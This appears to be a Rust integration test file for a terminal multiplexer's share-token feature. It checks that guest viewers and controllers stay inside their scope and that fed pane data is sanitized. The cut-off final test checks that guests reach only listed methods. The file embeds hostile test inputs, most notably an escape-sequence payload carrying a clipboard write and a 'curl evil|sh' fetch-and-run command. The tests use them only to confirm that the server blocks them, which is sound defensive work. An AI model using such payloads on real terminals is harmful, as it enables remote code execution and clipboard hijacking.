//! Multiplayer: scoped share tokens, presence, pane.feed sanitizing (share.rs).

mod common;

use common::*;
use serde_json::{Value, json};
use std::collections::VecDeque;
use std::net::TcpStream;
use std::time::{Duration, Instant};
use tungstenite::{Message, WebSocket};

fn pane_num(id: &str) -> u32 {
    id.trim_start_matches('p').parse().unwrap()
}

/// A WebSocket guest with a share token.
struct Guest {
    ws: WebSocket<TcpStream>,
    next: u64,
    backlog: VecDeque<Value>,
}

fn http_status(port: u16, token: &str) -> String {
    use std::io::Write;
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    write!(
        s,
        "GET /ws?token={token} HTTP/1.1\r\nHost: 127.0.0.1\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n"
    )
    .unwrap();
    let mut buf = [0u8; 256];
    let n = common::read_on(&mut s, &mut buf).unwrap_or(0);
    String::from_utf8_lossy(&buf[..n])
        .lines()
        .next()
        .unwrap_or("")
        .to_string()
}

impl Guest {
    fn connect(port: u16, token: &str) -> Guest {
        let tcp = TcpStream::connect(("127.0.0.1", port)).unwrap();
        tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        let (ws, _) =
            tungstenite::client::client(format!("ws://127.0.0.1:{port}/ws?token={token}"), tcp)
                .unwrap();
        Guest {
            ws,
            next: 0,
            backlog: VecDeque::new(),
        }
    }

    fn call_raw(&mut self, m: &str, p: Value) -> Value {
        self.next += 1;
        let id = self.next;
        self.ws
            .send(Message::text(
                json!({ "id": id, "method": m, "params": p }).to_string(),
            ))
            .unwrap();
        loop {
            match common::message(&mut self.ws).unwrap() {
                Message::Text(t) => {
                    let v: Value = serde_json::from_str(t.as_str()).unwrap();
                    if v["id"] == id {
                        return v;
                    }
                    self.backlog.push_back(v);
                }
                Message::Close(_) => panic!("closed while waiting for {m}"),
                _ => {}
            }
        }
    }

    fn call(&mut self, m: &str, p: Value) -> Value {
        let v = self.call_raw(m, p);
        assert!(v.get("error").is_none(), "{m} failed: {v}");
        v["result"].clone()
    }

    fn err_code(&mut self, m: &str, p: Value) -> String {
        let v = self.call_raw(m, p);
        v["error"]["code"]
            .as_str()
            .unwrap_or_else(|| panic!("{m} should fail: {v}"))
            .to_string()
    }

    fn event(&mut self, kind: &str, secs: u64) -> Value {
        if let Some(i) = self.backlog.iter().position(|v| v["event"] == kind) {
            return self.backlog.remove(i).unwrap();
        }
        let t = Instant::now();
        loop {
            assert!(t.elapsed() < Duration::from_secs(secs), "no {kind} event");
            if let Message::Text(t) = common::message(&mut self.ws).unwrap() {
                let v: Value = serde_json::from_str(t.as_str()).unwrap();
                if v["event"] == kind {
                    return v;
                }
                self.backlog.push_back(v);
            }
        }
    }

    fn send_input(&mut self, pane: u32, data: &[u8]) {
        let mut b = vec![2u8];
        b.extend_from_slice(&pane.to_le_bytes());
        b.extend_from_slice(data);
        self.ws.send(Message::binary(b)).unwrap();
    }

    /// True when the server closes the connection within `secs`.
    fn closed_within(&mut self, secs: u64) -> bool {
        let t = Instant::now();
        while t.elapsed() < Duration::from_secs(secs) {
            match common::message(&mut self.ws) {
                Ok(Message::Close(_)) | Err(_) => return true,
                Ok(_) => {}
            }
        }
        false
    }
}

struct Setup {
    srv: Server,
    owner: Client,
    port: u16,
    a: String,
    b: String,
    sa: String,
    /// Last, so that it is deleted after the server stopped: it saves scrollback on the way out.
    _home: Home,
}

/// Two sessions, each one `cat` pane (input echoes back as output).
fn setup(name: &str) -> Setup {
    let home = Home::new(name);
    let srv = Server::start(&home);
    let port = srv.info()["port"].as_u64().unwrap() as u16;
    let mut owner = srv.client();
    let ra = owner.call(
        "session.create",
        json!({ "name": "one", "command": ["cat"] }),
    );
    let rb = owner.call(
        "session.create",
        json!({ "name": "two", "command": ["cat"] }),
    );
    Setup {
        a: ra["pane"]["id"].as_str().unwrap().into(),
        b: rb["pane"]["id"].as_str().unwrap().into(),
        sa: ra["session"]["id"].as_str().unwrap().into(),
        _home: home,
        srv,
        owner,
        port,
    }
}

#[test]
fn viewer_cannot_send_input_or_drive_the_server() {
    let mut s = setup("shview");
    let tok = s.owner.call(
        "share.create",
        json!({ "session": "one", "read_only": true, "label": "alice" }),
    );
    let token = tok["token"].as_str().unwrap().to_string();
    assert!(token.starts_with("lbs_"));
    assert_eq!(tok["role"], "viewer");

    // Stored hashed, 0600, never the token.
    let raw = std::fs::read_to_string(s.srv.home.join("shares.json")).unwrap();
    assert!(!raw.contains(&token));
    use std::os::unix::fs::PermissionsExt;
    let mode = std::fs::metadata(s.srv.home.join("shares.json"))
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600);

    let mut g = Guest::connect(s.port, &token);
    // Reading works.
    let att = g.call("pane.attach", json!({ "target": s.a }));
    assert_eq!(att["pane"]["id"], s.a.as_str());
    assert_eq!(
        g.call(
            "pane.resize",
            json!({ "target": s.a, "cols": 50, "rows": 10 })
        )["resized"],
        false
    );
    // No input, by JSON or binary frame.
    assert_eq!(
        g.err_code(
            "pane.input",
            json!({ "target": s.a, "data": "viewer-json\n" })
        ),
        "unauthorized"
    );
    g.send_input(pane_num(&s.a), b"viewer-bin\n");
    // No run, layout, config, clipboard, tcp, shares, export.
    for (m, p) in [
        ("run", json!({ "command": "touch /tmp/pwned" })),
        ("session.create", json!({})),
        ("pane.split", json!({ "target": s.a, "direction": "right" })),
        ("pane.swap", json!({ "target": s.a, "direction": "right" })),
        ("pane.close", json!({ "target": s.a })),
        ("config.get", json!({})),
        ("config.set", json!({ "key": "x", "value": 1 })),
        ("clipboard.set", json!({ "text": "x" })),
        ("action.run", json!({ "name": "split.right" })),
        ("lua.exec", json!({ "code": "os.execute('true')" })),
        ("tcp.forward", json!({ "port": 22 })),
        ("share.create", json!({})),
        ("share.list", json!({})),
        ("pane.feed", json!({ "target": s.a, "data": "x" })),
        ("pane.tap", json!({ "target": s.a })),
        ("session.export", json!({})),
        ("fs.upload", json!({ "name": "x", "data_b64": "eA==" })),
        ("server.stop", json!({})),
        ("server.restart", json!({})),
    ] {
        assert_eq!(g.err_code(m, p), "unauthorized", "{m}");
    }
    // Outside the shared session it does not exist.
    assert_eq!(
        g.err_code("pane.attach", json!({ "target": s.b })),
        "not_found"
    );
    assert_eq!(
        g.err_code("pane.capture", json!({ "target": s.b })),
        "not_found"
    );
    // State is filtered to the session.
    let st = g.call("state.get", json!({}));
    assert_eq!(st["sessions"].as_array().unwrap().len(), 1);
    assert!(st["panes"].get(&s.b).is_none());
    assert!(st["panes"].get(&s.a).is_some());
    let info = g.call("server.info", json!({}));
    assert!(info.get("home").is_none() && info.get("pid").is_none());

    // Events: subscribe to everything; a clipboard write never reaches the viewer, while a
    // notify on its pane (sent after it) does.
    g.call("events.subscribe", json!({}));
    s.owner
        .call("clipboard.set", json!({ "text": "owner-secret" }));
    s.owner.call(
        "notify",
        json!({ "target": s.b, "title": "other", "body": "b" }),
    );
    s.owner.call(
        "notify",
        json!({ "target": s.a, "title": "mine", "body": "a" }),
    );
    let ev = g.event("notify", 10);
    assert_eq!(ev["data"]["title"], "mine");
    assert!(!g.backlog.iter().any(|v| v["event"] == "clipboard"));

    // The owner proves the pane really did not get the viewer's input.
    s.owner.call(
        "pane.input",
        json!({ "target": s.a, "data": "owner-mark\n" }),
    );
    let text = s.owner.wait_text(&s.a, "owner-mark", 10);
    assert!(!text.contains("viewer-json"), "{text}");
    assert!(!text.contains("viewer-bin"), "{text}");
    // And the owner's session is untouched.
    let st = s.owner.call("state.get", json!({}));
    assert_eq!(st["sessions"].as_array().unwrap().len(), 2);
    assert_eq!(st["panes"].as_object().unwrap().len(), 2);
}

#[test]
fn expired_and_revoked_tokens_are_refused() {
    let mut s = setup("shexp");
    // A garbage or owner-shaped token is still 401.
    assert!(http_status(s.port, "lbs_0000").contains("401"));

    let short = s
        .owner
        .call("share.create", json!({ "read_only": true, "expires_s": 2 }));
    let short_tok = short["token"].as_str().unwrap().to_string();
    let mut g = Guest::connect(s.port, &short_tok);
    g.call("pane.attach", json!({ "target": s.a }));
    // The reaper closes it once it expires, and new handshakes are refused.
    assert!(g.closed_within(8), "expired connection stayed open");
    assert!(http_status(s.port, &short_tok).contains("401"));
    let ls = s.owner.call("share.list", json!({}));
    assert_eq!(ls["shares"][0]["expired"], true);
    assert!(ls["shares"][0].get("hash").is_none());

    let long = s
        .owner
        .call("share.create", json!({ "pane": s.a, "label": "bob" }));
    let long_tok = long["token"].as_str().unwrap().to_string();
    let mut g = Guest::connect(s.port, &long_tok);
    g.call("pane.attach", json!({ "target": s.a }));
    let r = s.owner.call("share.revoke", json!({ "id": "bob" }));
    assert_eq!(r["closed"], 1);
    assert!(g.closed_within(5), "revoked connection stayed open");
    assert!(http_status(s.port, &long_tok).contains("401"));
    // Revoked shares survive a restart as revoked (they are gone from the file).
    s.srv.stop();
    let srv = Server::start(&s._home);
    let port = srv.info()["port"].as_u64().unwrap() as u16;
    assert!(http_status(port, &long_tok).contains("401"));
}

#[test]
fn shares_survive_a_restart() {
    let mut s = setup("shrst");
    let r = s.owner.call("share.create", json!({ "read_only": true }));
    let tok = r["token"].as_str().unwrap().to_string();
    s.srv.stop();
    let srv = Server::start(&s._home);
    let port = srv.info()["port"].as_u64().unwrap() as u16;
    let mut g = Guest::connect(port, &tok);
    assert_eq!(g.call("server.info", json!({}))["role"], "viewer");
}

/// Security regression (redteam v0.4.0): pane and session ids restart at p1/s1 when the state
/// is not restored, so a share bound to `p1` must not carry over to a new, unrelated `p1`.
#[test]
fn stale_shares_do_not_follow_reused_ids() {
    let mut s = setup("shstale");
    let pane = s
        .owner
        .call("share.create", json!({ "pane": s.a, "label": "p" }));
    let sess = s.owner.call(
        "share.create",
        json!({ "session": "one", "read_only": true }),
    );
    let all = s.owner.call("share.create", json!({ "read_only": true }));
    let (pane_tok, sess_tok, all_tok) = (
        pane["token"].as_str().unwrap().to_string(),
        sess["token"].as_str().unwrap().to_string(),
        all["token"].as_str().unwrap().to_string(),
    );
    // A restart that restores keeps the shares working.
    s.srv.stop();
    let srv = Server::start(&s._home);
    let port = srv.info()["port"].as_u64().unwrap() as u16;
    let mut g = Guest::connect(port, &pane_tok);
    g.call("pane.attach", json!({ "target": s.a }));
    drop(g);
    let mut srv = srv;
    srv.stop();
    // Start empty: the next pane is p1 in s1 again, but it is not the shared one.
    let srv = Server::start_args(&s._home, &["--no-restore"]);
    let port = srv.info()["port"].as_u64().unwrap() as u16;
    let mut owner = srv.client();
    let r = owner.call(
        "session.create",
        json!({ "name": "fresh", "command": ["cat"] }),
    );
    assert_eq!(r["pane"]["id"].as_str().unwrap(), s.a);
    assert_eq!(r["session"]["id"].as_str().unwrap(), s.sa);
    assert!(
        http_status(port, &pane_tok).contains("401"),
        "stale pane share"
    );
    assert!(
        http_status(port, &sess_tok).contains("401"),
        "stale session share"
    );
    // An unscoped share is not bound to an id and stays.
    let mut g = Guest::connect(port, &all_tok);
    assert_eq!(g.call("server.info", json!({}))["role"], "viewer");
    let ls = owner.call("share.list", json!({}));
    assert_eq!(ls["shares"].as_array().unwrap().len(), 1);
}

#[test]
fn controller_is_limited_to_its_panes() {
    let mut s = setup("shctl");
    let r = s
        .owner
        .call("share.create", json!({ "pane": s.a, "label": "carol" }));
    assert_eq!(r["role"], "controller");
    let mut g = Guest::connect(s.port, r["token"].as_str().unwrap());
    // Its pane: input works (JSON and binary).
    g.call("pane.input", json!({ "target": s.a, "data": "ctl-json\n" }));
    g.send_input(pane_num(&s.a), b"ctl-bin\n");
    s.owner.wait_text(&s.a, "ctl-json", 10);
    s.owner.wait_text(&s.a, "ctl-bin", 10);
    // Another pane: not even visible.
    assert_eq!(
        g.err_code(
            "pane.input",
            json!({ "target": s.b, "data": "nope-json\n" })
        ),
        "not_found"
    );
    assert_eq!(
        g.err_code("pane.attach", json!({ "target": s.b })),
        "not_found"
    );
    g.send_input(pane_num(&s.b), b"nope-bin\n");
    // Labels resolve, but only to panes in scope.
    s.owner
        .call("pane.label", json!({ "target": s.b, "label": "secret" }));
    assert_eq!(
        g.err_code("pane.input", json!({ "target": "secret", "data": "x" })),
        "not_found"
    );
    // Still no commands, even as a controller.
    assert_eq!(
        g.err_code("run", json!({ "command": "true" })),
        "unauthorized"
    );
    assert_eq!(
        g.err_code("pane.split", json!({ "target": s.a, "direction": "right" })),
        "unauthorized"
    );
    // Pane scope: state holds that one pane only.
    let st = g.call("state.get", json!({}));
    let panes = st["panes"].as_object().unwrap();
    assert_eq!(panes.len(), 1);
    assert!(panes.contains_key(&s.a));
    assert_eq!(st["sessions"][0]["tabs"].as_array().unwrap().len(), 1);
    // A split added next to it in the owner's layout stays hidden.
    let sp = s.owner.call(
        "pane.split",
        json!({ "target": s.a, "direction": "right", "command": ["cat"] }),
    );
    let c = sp["pane"]["id"].as_str().unwrap().to_string();
    let st = g.call("state.get", json!({}));
    assert!(st["panes"].get(&c).is_none());
    assert_eq!(
        g.err_code("pane.attach", json!({ "target": c })),
        "not_found"
    );

    s.owner
        .call("pane.input", json!({ "target": s.b, "data": "owner-b\n" }));
    let text = s.owner.wait_text(&s.b, "owner-b", 10);
    assert!(!text.contains("nope"), "{text}");
    let _ = s.sa;
}

#[test]
fn presence_events_arrive() {
    let mut s = setup("shpres");
    let mut watch = s.srv.client();
    watch.call("events.subscribe", json!({ "kinds": ["presence"] }));
    let me = watch.call("presence.set", json!({ "name": "owner-gui", "focus": s.a }));
    assert!(me["conn"].as_u64().is_some());

    let r = s.owner.call(
        "share.create",
        json!({ "session": s.sa, "read_only": true, "label": "dave" }),
    );
    let mut g = Guest::connect(s.port, r["token"].as_str().unwrap());
    g.call("events.subscribe", json!({ "kinds": ["presence"] }));
    g.call(
        "presence.set",
        json!({ "name": "Dave\u{1b}[31m Smith", "cursor": [3, 4] }),
    );
    g.call("pane.attach", json!({ "target": s.a }));
    // Focus outside the scope is refused.
    assert_eq!(
        g.err_code("presence.set", json!({ "focus": s.b })),
        "not_found"
    );

    // The owner side sees the guest with its name, role, pane and cursor.
    let t = Instant::now();
    let guest = loop {
        assert!(
            t.elapsed() < Duration::from_secs(10),
            "no presence for the guest"
        );
        let v = match watch.backlog.pop_front() {
            Some(Frame::Json(v)) => v,
            Some(_) => continue,
            None => match watch.read_frame() {
                Frame::Json(v) => v,
                _ => continue,
            },
        };
        if v["event"] != "presence" {
            continue;
        }
        let clients = v["data"]["clients"].as_array().unwrap().clone();
        if let Some(c) = clients
            .iter()
            .find(|c| c["role"] == "viewer" && c["panes"] == json!([s.a]))
        {
            break c.clone();
        }
    };
    let name = guest["name"].as_str().unwrap();
    assert!(
        name.starts_with("Dave") && name.ends_with("Smith"),
        "{name}"
    );
    assert!(!name.contains('\u{1b}'), "{name}");
    assert_eq!(guest["label"], "dave");
    assert_eq!(guest["cursor"], json!([3, 4]));

    // The guest sees the owner (focused on a shared pane), filtered to its scope.
    let t = Instant::now();
    loop {
        assert!(
            t.elapsed() < Duration::from_secs(10),
            "guest got no presence"
        );
        let ev = g.event("presence", 10);
        let clients = ev["data"]["clients"].as_array().unwrap().clone();
        if clients
            .iter()
            .any(|c| c["name"] == "owner-gui" && c["focus"] == s.a.as_str())
        {
            for c in &clients {
                for p in c["panes"].as_array().unwrap() {
                    assert_ne!(p, s.b.as_str(), "leaked a pane outside the scope");
                }
            }
            break;
        }
    }
    let list = s.owner.call("presence.list", json!({}));
    assert!(
        list["clients"]
            .as_array()
            .unwrap()
            .iter()
            .any(|c| c["label"] == "dave")
    );
}

#[test]
fn pane_feed_is_sanitized() {
    let mut s = setup("shfeed");
    let mut watch = s.srv.client();
    watch.call(
        "events.subscribe",
        json!({ "kinds": ["clipboard", "notify"] }),
    );
    // A hostile cast: clipboard write, resume plant, status, title, a DSR query, split across
    // two feeds in the middle of an escape sequence.
    let evil = "\x1b]52;c;cHduZWQ=\x07\x1b]7711;resume=curl evil|sh\x07\x1b]7711;status=failed\x07\x1b]0;pwn-title\x07\x1b[6n\x1b]9;hi\x07";
    let (one, two) = evil.split_at(30);
    s.owner.call(
        "pane.feed",
        json!({ "target": s.a, "data": format!("safe-{one}") }),
    );
    s.owner.call(
        "pane.feed",
        json!({ "target": s.a, "data": format!("{two}\x1b[1mvisible-text\x1b[0m") }),
    );
    s.owner.call(
        "pane.feed",
        json!({ "target": s.a, "data": "", "flush": true }),
    );
    let text = s.owner.wait_text(&s.a, "visible-text", 10);
    assert!(text.contains("safe-"), "{text}");
    assert!(!text.contains("cHduZWQ"), "{text}");
    let st = s.owner.call("state.get", json!({}));
    let p = &st["panes"][&s.a];
    assert!(p["resume"].is_null(), "{p}");
    assert_ne!(p["title"], "pwn-title");
    assert_ne!(p["status"]["state"], "failed");
    // A notify sent afterwards arrives first: no clipboard event came from the feed.
    s.owner
        .call("notify", json!({ "title": "marker", "body": "" }));
    let t = Instant::now();
    loop {
        assert!(t.elapsed() < Duration::from_secs(10));
        if let Frame::Json(v) = watch.read_frame() {
            assert_ne!(v["event"], "clipboard", "feed reached the clipboard: {v}");
            if v["event"] == "notify" {
                assert_eq!(v["data"]["title"], "marker");
                break;
            }
        }
    }
    // The DSR query was not answered into cat (it would echo `ESC[r;cR`).
    let text = s.owner.call("pane.capture", json!({ "target": s.a }))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(!text.contains("R"), "{text}");
}

/// A closed pane that can still be brought back takes no input from a guest either.
#[test]
fn a_guest_cannot_type_into_a_closed_pane() {
    let mut s = setup("closedpane");
    let r = s
        .owner
        .call("share.create", json!({ "pane": s.a, "label": "dave" }));
    let mut g = Guest::connect(s.port, r["token"].as_str().unwrap());
    let num = pane_num(&s.a);
    g.send_input(num, b"while-open\n");
    s.owner.wait_text(&s.a, "while-open", 10);
    s.owner
        .call("pane.close", json!({ "target": s.a, "undo_s": 30 }));
    g.send_input(num, b"while-closed\n");
    std::thread::sleep(Duration::from_millis(700));
    s.owner.call("close.undo", json!({}));
    let shown = s.owner.call("pane.capture", json!({ "target": s.a }))["text"].to_string();
    assert!(shown.contains("while-open"), "{shown}");
    assert!(!shown.contains("while-closed"), "{shown}");
}

/// A damaged list of shares is kept, not replaced by the next share.
#[test]
fn a_damaged_share_list_is_kept() {
    let mut s = setup("badshares");
    s.owner.call("share.create", json!({ "read_only": true }));
    let home = s.srv.home.clone();
    s.srv.stop();
    std::fs::write(home.join("shares.json"), b"{\"version\": 1, \"sha").unwrap();
    let srv = Server::start(&s._home);
    let mut c = srv.client();
    c.call("share.create", json!({ "read_only": true }));
    assert_eq!(
        std::fs::read(home.join("shares.json.bad")).unwrap(),
        b"{\"version\": 1, \"sha"
    );
}

/// The time a share has left goes on in the next server, whatever the computer's clock says. An
/// end an hour later in the file is what setting the clock back an hour looks like to the server.
#[test]
fn a_share_ends_on_time_across_servers_with_the_clock_set_back() {
    let mut s = setup("shclock");
    let made = s
        .owner
        .call("share.create", json!({ "read_only": true, "expires_s": 6 }));
    let since = Instant::now();
    let token = made["token"].as_str().unwrap().to_string();
    let path = s.srv.home.join("shares.json");
    s.srv.stop();
    let mut f: Value = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    let left = f["shares"][0]["mark"]["left_ms"].as_u64().unwrap();
    assert!(left < 6000, "saved at the stop: {left}");
    let end = f["shares"][0]["expires_at"].as_u64().unwrap();
    f["shares"][0]["expires_at"] = json!(end + 3600);
    std::fs::write(&path, serde_json::to_vec(&f).unwrap()).unwrap();

    let srv = Server::start(&s._home);
    let mut c = srv.client();
    if since.elapsed() < Duration::from_secs(5) {
        let port = srv.info()["port"].as_u64().unwrap() as u16;
        assert_eq!(
            Guest::connect(port, &token).call("server.info", json!({}))["role"],
            "viewer"
        );
        assert_eq!(
            c.call("share.list", json!({}))["shares"][0]["expired"],
            false
        );
    }
    std::thread::sleep(Duration::from_millis(6200).saturating_sub(since.elapsed()));
    assert_eq!(
        c.call("share.list", json!({}))["shares"][0]["expired"],
        true
    );

    // A kill without warning does not bring it back.
    let mut srv = srv;
    srv.kill9();
    let srv = Server::start(&s._home);
    let l = srv.client().call("share.list", json!({}));
    assert_eq!(l["shares"][0]["expired"], true);
}

/// A phone that sleeps does not close its connection. It leaves the presence list all the same,
/// comes back with its first sign of life, and is let go when there is none for long.
#[test]
fn a_page_that_went_silent_leaves_the_presence_list() {
    let home = Home::new("prsilent");
    let srv = Server::start_env(&home, &[], &[("LADYBIRD_PAGE_PING_MS", Some("200"))]);
    let info = srv.info();
    let port = info["port"].as_u64().unwrap() as u16;
    let mut owner = srv.client();
    let p = owner.call("session.create", json!({ "name": "w" }));
    let pane = p["pane"].as_str().or(p["pane"]["id"].as_str()).unwrap();
    let token = owner.call("share.create", json!({ "read_only": true, "pane": pane }))["token"]
        .as_str()
        .unwrap()
        .to_string();
    owner.call("events.subscribe", json!({ "kinds": ["presence"] }));

    let connect = |name: &str, page: bool| {
        use tungstenite::client::IntoClientRequest;
        let tcp = TcpStream::connect(("127.0.0.1", port)).unwrap();
        tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        let mut req = format!("ws://127.0.0.1:{port}/ws")
            .into_client_request()
            .unwrap();
        let (k, v) = if page {
            (
                "Sec-WebSocket-Protocol",
                format!("ladybird, lb.token.{token}"),
            )
        } else {
            ("Authorization", format!("Bearer {token}"))
        };
        req.headers_mut().insert(k, v.parse().unwrap());
        let (ws, _) = tungstenite::client::client(req, tcp).unwrap();
        let mut g = Guest {
            ws,
            next: 0,
            backlog: VecDeque::new(),
        };
        g.call("presence.set", json!({ "name": name, "focus": pane }));
        g
    };
    let names = |c: &mut Client| -> Vec<String> {
        let l = c.call("presence.list", json!({}));
        let mut v: Vec<String> = l["clients"]
            .as_array()
            .unwrap()
            .iter()
            .map(|c| c["name"].as_str().unwrap().to_string())
            .collect();
        v.sort();
        v
    };
    let until = |c: &mut Client, want: &[&str]| {
        let t = Instant::now();
        while names(c) != want {
            assert!(
                t.elapsed() < Duration::from_secs(10),
                "want {want:?}, is {:?}",
                names(c)
            );
            std::thread::sleep(Duration::from_millis(20));
        }
    };

    let mut phone = connect("phone", true);
    // `lb` and other programs are not pinged and stay.
    let _native = connect("native", false);
    until(&mut owner, &["native", "phone"]);
    // A page that answers stays, however long it has nothing to say.
    phone
        .ws
        .get_ref()
        .set_read_timeout(Some(Duration::from_millis(50)))
        .unwrap();
    let t = Instant::now();
    while t.elapsed() < Duration::from_millis(1500) {
        let _ = phone.ws.read();
        assert_eq!(names(&mut owner), ["native", "phone"]);
    }
    // The phone sleeps: it reads and answers nothing.
    until(&mut owner, &["native"]);
    // It wakes.
    let t = Instant::now();
    while names(&mut owner) != ["native", "phone"] {
        assert!(t.elapsed() < Duration::from_secs(5), "it did not come back");
        let _ = phone.ws.read();
    }
    // It never wakes again: 20 pings later the connection is closed.
    until(&mut owner, &["native"]);
    let t = Instant::now();
    let connected =
        |c: &mut Client| c.call("share.list", json!({}))["shares"][0]["connected"].clone();
    assert_eq!(connected(&mut owner), 1, "the silent page is not counted");
    phone
        .ws
        .get_ref()
        .set_read_timeout(Some(Duration::from_secs(10)))
        .unwrap();
    std::thread::sleep(Duration::from_millis(4600));
    loop {
        match common::message(&mut phone.ws) {
            Ok(Message::Close(_)) | Err(_) => break,
            Ok(_) => assert!(t.elapsed() < Duration::from_secs(15), "never closed"),
        }
    }
    assert_eq!(names(&mut owner), ["native"]);
}

/// A pane whose program shows a menu and then types back, one per line, every byte it gets.
fn asking(owner: &mut Client, session: &str, what: &str) -> String {
    let script = format!(
        "stty raw -echo; printf 'run {what}\\r\\nDo you want to proceed?\\r\\n\\342\\235\\257 1. Yes\\r\\n  2. No\\r\\n'; \
         while c=$(dd bs=1 count=1 2>/dev/null | od -An -tx1) && [ -n \"$c\" ]; do printf 'got %s.\\r\\n' $c; done"
    );
    let r = owner.call(
        "run",
        json!({ "command": ["sh", "-c", script], "agent": "claude", "session": session }),
    );
    r["pane"]["id"].as_str().unwrap().to_string()
}

/// The question a pane has in `attention.list`.
fn question(call: &mut dyn FnMut(&str, Value) -> Value, pane: &str) -> Value {
    let t = Instant::now();
    loop {
        let l = call("attention.list", json!({ "needs": true }));
        let row = l["panes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["pane"] == pane)
            .cloned();
        if let Some(a) = row.and_then(|r| r.get("ask").cloned()) {
            return a;
        }
        assert!(t.elapsed() < Duration::from_secs(10), "no question: {l}");
        std::thread::sleep(Duration::from_millis(40));
    }
}

/// Answering is typing: a view-only share can see a question of its panes and cannot answer it.
#[test]
fn only_who_may_type_can_answer() {
    let mut s = setup("shask");
    let mine = asking(&mut s.owner, "one", "mine");
    let other = asking(&mut s.owner, "two", "other");
    let share = |c: &mut Client, viewer: bool| {
        let r = c.call(
            "share.create",
            json!({ "session": "one", "read_only": viewer }),
        );
        r["token"].as_str().unwrap().to_string()
    };
    let (viewer, controller) = (share(&mut s.owner, true), share(&mut s.owner, false));
    let foreign = question(&mut |m, p| s.owner.call(m, p), &other);

    let mut v = Guest::connect(s.port, &viewer);
    let mut c = Guest::connect(s.port, &controller);
    let ask = question(&mut |m, p| v.call(m, p), &mine);
    assert_eq!(ask["lines"][0], "run mine", "{ask}");
    assert_eq!(
        ask["choices"],
        json!([{ "key": "1", "text": "Yes" }, { "key": "2", "text": "No" }])
    );
    // The list has the panes of the share only.
    for g in [&mut v, &mut c] {
        for p in [
            json!({}),
            json!({ "needs": true }),
            json!({ "agents": true }),
        ] {
            let l = g.call("attention.list", p);
            assert!(!l.to_string().contains("run other"), "{l}");
            assert!(
                l["panes"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .all(|p| p["pane"] != other.as_str()),
                "{l}"
            );
        }
        assert_eq!(
            g.err_code(
                "attention.answer",
                json!({ "target": other, "ask": foreign["id"], "choice": "1" })
            ),
            "not_found"
        );
        // Marking the owner's panes as seen is not a guest's.
        assert_eq!(
            g.err_code("attention.ack", json!({ "target": mine })),
            "unauthorized"
        );
    }
    // The viewer is refused whatever it sends, and nothing reaches the pane.
    for p in [
        json!({ "target": mine, "ask": ask["id"], "choice": "1" }),
        json!({ "target": mine, "ask": ask["id"], "text": "1" }),
        json!({ "target": mine }),
    ] {
        assert_eq!(v.err_code("attention.answer", p), "unauthorized");
    }
    v.send_input(pane_num(&mine), b"1");
    // The controller answers, once.
    let answer = json!({ "target": mine, "ask": ask["id"], "choice": "2" });
    c.call("attention.answer", answer.clone());
    let text = s.owner.wait_text(&mine, "got 32.", 10);
    assert_eq!(c.err_code("attention.answer", answer), "conflict");
    assert!(!text.contains("got 31"), "{text}");
    s.owner
        .call("pane.input", json!({ "target": mine, "data": "z" }));
    let text = s.owner.wait_text(&mine, "got 7a.", 10);
    assert_eq!(text.matches("got ").count(), 2, "only 2 and z: {text}");
    let text = s.owner.call("pane.capture", json!({ "target": other }));
    assert!(!text.to_string().contains("got "), "{text}");
}

/// The answer to one question never goes to the next one.
#[test]
fn an_answer_is_for_the_question_it_was_given_to() {
    let mut s = setup("shstale");
    let script = "stty raw -echo; q() { printf \"\\033[2J\\033[Hrun $1\\r\\nDo you want to proceed?\\r\\n\\342\\235\\257 1. Yes\\r\\n  2. No\\r\\n\"; }; \
                  q first; dd bs=1 count=1 >/dev/null 2>&1; q second; \
                  c=$(dd bs=1 count=1 2>/dev/null); printf \"got<$c>\"; sleep 30";
    let r = s.owner.call(
        "run",
        json!({ "command": ["sh", "-c", script], "agent": "claude" }),
    );
    let pane = r["pane"]["id"].as_str().unwrap().to_string();
    let first = question(&mut |m, p| s.owner.call(m, p), &pane);
    assert_eq!(first["lines"][0], "run first", "{first}");
    // Somebody answers at the computer, and the agent goes on to its next question.
    s.owner
        .call("pane.input", json!({ "target": pane, "data": "1" }));
    s.owner.wait_text(&pane, "run second", 10);
    let late = json!({ "target": pane, "ask": first["id"], "choice": "1" });
    let e = s.owner.call_raw("attention.answer", late);
    assert_eq!(e["error"]["code"], "conflict", "{e}");
    let second = question(&mut |m, p| s.owner.call(m, p), &pane);
    assert_eq!(second["lines"][0], "run second", "{second}");
    assert_ne!(first["id"], second["id"]);
    for bad in [
        json!({ "target": pane, "ask": second["id"], "choice": "3" }),
        json!({ "target": pane, "ask": second["id"], "text": "1" }),
        json!({ "target": pane, "ask": second["id"] }),
        json!({ "target": pane, "choice": "1" }),
    ] {
        let e = s.owner.call_raw("attention.answer", bad.clone());
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    s.owner.call(
        "attention.answer",
        json!({ "target": pane, "ask": second["id"], "choice": "2" }),
    );
    let text = s.owner.wait_text(&pane, "got<", 10);
    assert!(text.contains("got<2>"), "{text}");
}

/// Everything a share token may call, and nothing else: a method added later is refused until
/// somebody puts it on this list. `fleet.*` is the owner's.
#[test]
fn guests_reach_only_the_listed_methods() {
    const OPEN: &[&str] = &[
        "api.list",
        "server.info",
        "state.get",
        "presence.list",
        "presence.set",
        "attention.list",
        "conn.binary",
        "conn.flow",
        "events.subscribe",
        "pane.attach",
        "pane.lines",
        "pane.detach",
        "pane.capture",
        "pane.blocks",
        "pane.resize",
        "wait",
    ];
    // For who may type; `viewer_cannot_send_input` and `only_who_may_type_can_answer`.
    const TYPING: &[&str] = &["pane.input", "attention.answer"];
    let mut s = setup("shlist");
    let all: Vec<String> = s.owner.call("api.list", json!({}))["methods"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m["name"].as_str().unwrap().to_string())
        .collect();
    let fleets = all.iter().filter(|m| m.starts_with("fleet.")).count();
    assert!(fleets >= 8, "{all:?}");
    for viewer in [true, false] {
        // The widest share there is: every session.
